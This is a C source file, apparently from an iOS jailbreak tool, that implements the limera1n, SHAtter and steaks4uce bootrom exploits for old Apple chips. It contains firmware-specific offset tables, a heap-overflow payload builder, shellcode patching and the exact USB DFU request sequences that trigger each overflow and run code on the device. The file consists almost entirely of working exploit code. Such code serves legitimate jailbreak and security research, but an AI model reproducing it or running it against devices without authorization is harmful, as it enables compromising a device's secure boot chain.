/* A4-era exploits, ported to match primepwn exactly (the proven reference):
 *   steaks4uce (s5l8720) by pod2g
 *   limera1n   (s5l8920/8922/8930) by geohot
 *   SHAtter    (s5l8930) by posixninja and pod2g
 * Drives the shared usb.c device layer; each acquire is a fresh enumeration,
 * matching primepwn's irecv_open_with_ecid / release semantics. */
#include "legacy.h"
#include "dfu.h"
#include "exec.h"
#include "payload.h"
#include "util.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Shellcode blobs built from source (axi0mX/ipwndfu .S); steaks4uce/limera1n
 * patch their trailing 0xBAD00001+i placeholders in place. */
#include "payloads/limera1n_shellcode.h"
#include "payloads/shatter_shellcode.h"
#include "payloads/steaks4uce_shellcode.h"

#define DATA_TIMEOUT    5000

/* --- steaks4uce heap payload + per-SRTG shellcode constants (from primepwn) --- */
static const uint32_t steaks4uce_payload[] = {
	0x84, 0x05, 0x80, 0x22026280, 0xFFFFFFFF, 0x138, 0x100, 0x0, 0x0, 0x0,
	0x15, 0x2, 0x22000001, 0x2202D7FC
};
/* #1-26 from ipwndfu (#8 raised to 0x400 for the added code; #13 unused). #27-44 are
 * from the APROM dumps, in steaks4uce_shellcode.S order. */
#define STEAKS4UCE_NCONST 44
static const uint32_t steaks4uce_c_240_4[STEAKS4UCE_NCONST] = {
	0x22030000, 0x3af5, 0x486d, 0x6c81, 0x1059, 0x560, 0x2202d800, 0x400, 0x795c, 0x534,
	0x280, 0x83cd, 0x30e9, 0x22000000, 0x24000, 0x220241ac, 0x1955, EXEC_MAGIC, 0x1bf1, 0x3339,
	0x1c19, 0x58, 0x54, 0x1c5d, 0x22cd, 0x23a3,
	0x22024664, 0x22024640, 0x7840, 0x22026000, 0x6000, 0x1a59,
	0x2f49, 0x178d, 0xe85, 0xf75, 0x308d, 0x2f6d, 0x30d1, 0x9c9, 0x1049, 0x9b41, 0x9b38, 0x22024760
};
static const uint32_t steaks4uce_c_240_5_1[STEAKS4UCE_NCONST] = {
	0x22030000, 0x3afd, 0x4875, 0x6c89, 0x1059, 0x560, 0x2202d800, 0x400, 0x7964, 0x534,
	0x280, 0x83d5, 0x30f1, 0x22000000, 0x24000, 0x220241ac, 0x1955, EXEC_MAGIC, 0x1bf9, 0x3341,
	0x1c21, 0x58, 0x54, 0x1c65, 0x22d5, 0x23ab,
	0x22024664, 0x22024640, 0x7848, 0x22026000, 0x6000, 0x1a59,
	0x2f51, 0x178d, 0xe85, 0xf75, 0x3095, 0x2f75, 0x30d9, 0x9c9, 0x1049, 0x9d6d, 0x9d64, 0x22024760
};

/* --- limera1n per-SRTG shellcode constants: #1-22 from primepwn (#9, the ROM's
 * usb_wait_for_image, is no longer called); #23-48 are its globals/callees for the shellcode's
 * copy (from the APROM dumps, in limera1n_shellcode.S order). --- */
#define LIMERA1N_NCONST 48
static const uint32_t limera1n_c_359_3[LIMERA1N_NCONST] = {
	0x84031800, 1024, 0x83d4, 0x84034000, 0x43c9, 0x5ded, 0x84024820, 0x8e7d, 0x349d,
	0x84000000, 0x24000, 0x84024228, 0x1ccd, EXEC_MAGIC, 0x1f79, 0x3969, 0x1fa1, 0x60,
	0x50, 0x1fe5, 0x2655, 0x277b,
	0x840247cc, 0x840247d0, 0x1aa9, 0x840247ec, 0x840247c8, 0x84024770, 0x84024777, 0xa849, 0xa840,
	0x3301, 0x84024790, 0x84024794, 0x840247e8, 0x84024798, 0x840247d4, 0x8402479c, 0x3de1, 0xf25,
	0x840247a4, 0x3761, 0x3325, 0x3469, 0x1021, 0x407d, 0x1185, 0x8402476c
};
static const uint32_t limera1n_c_359_3_2[LIMERA1N_NCONST] = {
	0x84031800, 1024, 0x83dc, 0x84034000, 0x43d1, 0x5df5, 0x84024820, 0x8e85, 0x34a5,
	0x84000000, 0x24000, 0x84024228, 0x1ccd, EXEC_MAGIC, 0x1f81, 0x3971, 0x1fa9, 0x60,
	0x50, 0x1fed, 0x265d, 0x2783,
	0x840247cc, 0x840247d0, 0x1aa9, 0x840247ec, 0x840247c8, 0x84024770, 0x84024777, 0xa851, 0xa848,
	0x3309, 0x84024790, 0x84024794, 0x840247e8, 0x84024798, 0x840247d4, 0x8402479c, 0x3de9, 0xf25,
	0x840247a4, 0x3769, 0x332d, 0x3471, 0x1021, 0x4085, 0x1185, 0x8402476c
};
static const uint32_t limera1n_c_359_5[LIMERA1N_NCONST] = {
	0x84031800, 1024, 0x8564, 0x84034000, 0x43b9, 0x5f75, 0x84024750, 0x901d, 0x36e5,
	0x84000000, 0x24000, 0x84024158, 0x1a51, EXEC_MAGIC, 0x1f25, 0x39dd, 0x1f0d, 0x64,
	0x60, 0x2113, 0x2665, 0x276d,
	0x840246fc, 0x84024700, 0x1e89, 0x8402471c, 0x840246f8, 0x840246a0, 0x840246a7, 0xa785, 0xa77c,
	0x3371, 0x840246c0, 0x840246c4, 0x84024718, 0x840246c8, 0x84024704, 0x840246cc, 0x3e69, 0x10a5,
	0x840246d4, 0x3685, 0x3595, 0x33a1, 0x9d5, 0x3f85, 0xaf7, 0x84024698
};
static const uint32_t limera1n_c_574_4[LIMERA1N_NCONST] = {
	0x84039800, 1024, 0x84dc, 0x8403c000, 0x4e8d, 0x690d, 0x8402e0e0, 0x90c9, 0x4c85,
	0x84000000, 0x2c000, 0x8402dbcc, 0x3b95, EXEC_MAGIC, 0x7469, 0x5a5d, 0x7451, 0x68,
	0x64, 0x412d, 0x46db, 0x47db,
	0x8402d508, 0x8402d50c, 0x3fd5, 0x8402d528, 0x8402d504, 0x8402d4a8, 0x8402d4af, 0xa764, 0xa758,
	0x4901, 0x8402d4c8, 0x8402d4cc, 0x8402d524, 0x8402d4d0, 0x8402d510, 0x8402d4d4, 0x5f4d, 0x7051,
	0x8402d4dc, 0x4c25, 0x4b3d, 0x4945, 0x69b9, 0x606d, 0x6ac1, 0x8402d4a0
};

static bool
acquire(usb_handle_t *h) {
	return usb_acquire(h, USB_EXPLOIT_TIMEOUT);
}

static void
reset_counters(usb_handle_t *h) {
	usb_ctrl(h, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 0, 1000);
}

static bool
pwned(usb_handle_t *h, const char *marker) {
	return strcasestr(h->serial, marker) != NULL;
}

/* ---------------- exploits (mirroring primepwn) ---------------- */

static bool
limera1n_generate(usb_handle_t *h, unsigned char **out, size_t *out_len) {
	const uint32_t *constants;
	uint32_t exploit_lr, shellcode_address = 0x84000400 + 1, header[4];
	size_t i;
	unsigned char heap_block[64], *p;

	switch(h->cpid) {
		case 0x8920:
			constants = (h->srtg != NULL && strstr(h->srtg, "iBoot-359.3]") != NULL) ? limera1n_c_359_3 : limera1n_c_359_3_2;
			exploit_lr = 0x84033FA4;
			break;
		case 0x8922:
			constants = limera1n_c_359_5;
			exploit_lr = 0x84033F98;
			break;
		case 0x8930:
			constants = limera1n_c_574_4;
			exploit_lr = 0x8403BF9C;
			break;
		default:
			fputs("ERROR: No limera1n offsets for this device.\n", stderr);
			return false;
	}
	if(limera1n_shellcode_bin_len > constants[1]) {
		fprintf(stderr, "ERROR: Shellcode (0x%x bytes) exceeds its relocation size.\n", limera1n_shellcode_bin_len);
		return false;
	}
	header[0] = 0x405;
	header[1] = 0x101;
	header[2] = shellcode_address;
	header[3] = exploit_lr;
	memcpy(heap_block, header, 16);
	memset(heap_block + 16, 0xCC, 48);

	*out_len = 64 * 16 + limera1n_shellcode_bin_len;
	if((*out = malloc(*out_len)) == NULL) {
		return false;
	}
	p = *out;
	for(i = 0; i < 16; ++i) {
		memcpy(p, heap_block, 64);
		p += 64;
	}
	memcpy(p, limera1n_shellcode_bin, limera1n_shellcode_bin_len);
	/* A placeholder the shellcode no longer uses is simply absent. */
	if(patch_placeholders(p, limera1n_shellcode_bin_len, 4, constants, LIMERA1N_NCONST) < 0) {
		free(*out);
		return false;
	}
	return true;
}

static bool
limera1n_exploit(usb_handle_t *h) {
	unsigned char *payload, assert_buf[1], buf[DFU_MAX_TRANSFER_SZ];
	size_t payload_len;
	bool sent;

	puts("*** limera1n exploit by geohot ***");
	if(!limera1n_generate(h, &payload, &payload_len)) {
		return false;
	}
	memset(buf, 'A', sizeof(buf));
	sent = dfu_send(h, payload, payload_len, DATA_TIMEOUT);
	free(payload);
	if(!sent) {
		return false;
	}
	usb_ctrl(h, DFU_REQ_IN, DFU_DNLOAD, 0, 0, assert_buf, 1, 100);
	/* Must be cut off mid-data: a 10ms sync timeout isn't honoured on macOS, where the
	 * whole 0x800 goes through (~15ms) and the overflow never happens. */
	usb_async_cancel(h, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, buf, sizeof(buf), 10 * 1000000);
	usb_ctrl(h, DFU_REQ_OUT, DFU_UPLOAD, 0, 0, NULL, 0, 100);
	usb_reset(h);
	usb_release(h);
	if(!acquire(h)) return false;
	dfu_request_image_validation(h);
	usb_release(h);
	if(!acquire(h)) return false;
	return pwned(h, "PWND:[limera1n]");
}

/* ipwndfu SHAtter.generate_payload(): the shellcode only runs from behind this
 * Img3 header; sent bare, the device never comes back on USB. */
static unsigned char *
shatter_generate(size_t *out_len) {
	enum { DATA_LEN = 44, TAGS_LEN = DATA_LEN + 24, HDR_LEN = 20 };
	unsigned char *p;

	*out_len = HDR_LEN + TAGS_LEN + shatter_shellcode_bin_len;
	if((p = malloc(*out_len)) == NULL) {
		return NULL;
	}
	memcpy(p, "3gmI", 4);
	put_le(p + 4, HDR_LEN + TAGS_LEN, 4);
	put_le(p + 8, TAGS_LEN, 4);
	put_le(p + 12, DATA_LEN, 4);
	memcpy(p + 16, "ssbi", 4);
	memset(p + 20, 0xF0, 40);
	put_le(p + 60, 0x8402F198 + 1, 4);
	memcpy(p + 64, "HSHS", 4);
	put_le(p + 68, 12, 4);
	put_le(p + 72, 0, 4);
	memcpy(p + 76, "TREC", 4);
	put_le(p + 80, 12, 4);
	put_le(p + 84, 0, 4);
	memcpy(p + HDR_LEN + TAGS_LEN, shatter_shellcode_bin, shatter_shellcode_bin_len);
	return p;
}

static bool
shatter_exploit(usb_handle_t *h) {
	unsigned char *payload;
	size_t payload_len;
	bool sent;

	puts("*** SHAtter exploit by posixninja and pod2g ***");
	reset_counters(h);
	dfu_upload_discard(h, 0x40, DATA_TIMEOUT);
	usb_reset(h);
	usb_release(h);
	if(!acquire(h)) return false;
	dfu_request_image_validation(h);
	usb_release(h);
	if(!acquire(h)) return false;
	dfu_upload_discard(h, 0x2C000, DATA_TIMEOUT);
	usb_release(h);
	sleep_ms(500);
	if(!acquire(h)) return false;
	reset_counters(h);
	dfu_upload_discard(h, 0x140, DATA_TIMEOUT);
	usb_reset(h);
	usb_release(h);
	if(!acquire(h)) return false;
	dfu_request_image_validation(h);
	usb_release(h);
	if(!acquire(h)) return false;
	if((payload = shatter_generate(&payload_len)) == NULL) return false;
	sent = dfu_send(h, payload, payload_len, DATA_TIMEOUT);
	free(payload);
	if(!sent) return false;
	dfu_upload_discard(h, 0x2C000, DATA_TIMEOUT);
	usb_release(h);
	sleep_ms(500);
	if(!acquire(h)) return false;
	return pwned(h, "PWND:[SHAtter]");
}

static bool
steaks4uce_exploit(usb_handle_t *h) {
	const uint32_t *constants = (h->srtg != NULL && strstr(h->srtg, "iBoot-240.4]") != NULL) ? steaks4uce_c_240_4 : steaks4uce_c_240_5_1;
	unsigned char payload[0x138];

	puts("*** steaks4uce exploit by pod2g ***");
	if(patch_placeholders(steaks4uce_shellcode_bin, steaks4uce_shellcode_bin_len, 4, constants, STEAKS4UCE_NCONST) < 0) {
		return false;
	}
	memset(payload, 0, sizeof(payload));
	memcpy(payload + 0x100, steaks4uce_payload, sizeof(steaks4uce_payload));

	reset_counters(h);
	if(!dfu_send(h, steaks4uce_shellcode_bin, steaks4uce_shellcode_bin_len, DATA_TIMEOUT) ||
	   !dfu_send(h, payload, sizeof(payload), DATA_TIMEOUT)) {
		return false;
	}
	usb_ctrl(h, DFU_REQ_IN, DFU_DNLOAD, 0, 0, payload, sizeof(payload), 1000);
	usb_release(h);
	if(!acquire(h)) return false;
	usb_reset(h);
	usb_release(h);
	if(!acquire(h)) return false;
	return pwned(h, "PWND:[steaks4uce]");
}

bool
legacy_pwn(usb_handle_t *handle, const device_config_t *cfg, bool use_limera1n) {
	technique_t tech = cfg->technique;

	if(cfg->cpid == 0x8930 && use_limera1n) {
		tech = TECH_LIMERA1N;
	}
	if(!acquire(handle)) {
		return false;
	}
	switch(tech) {
		case TECH_LIMERA1N:   return limera1n_exploit(handle);
		case TECH_SHATTER:    return shatter_exploit(handle);
		case TECH_STEAKS4UCE: return steaks4uce_exploit(handle);
		default:              return false;
	}
}
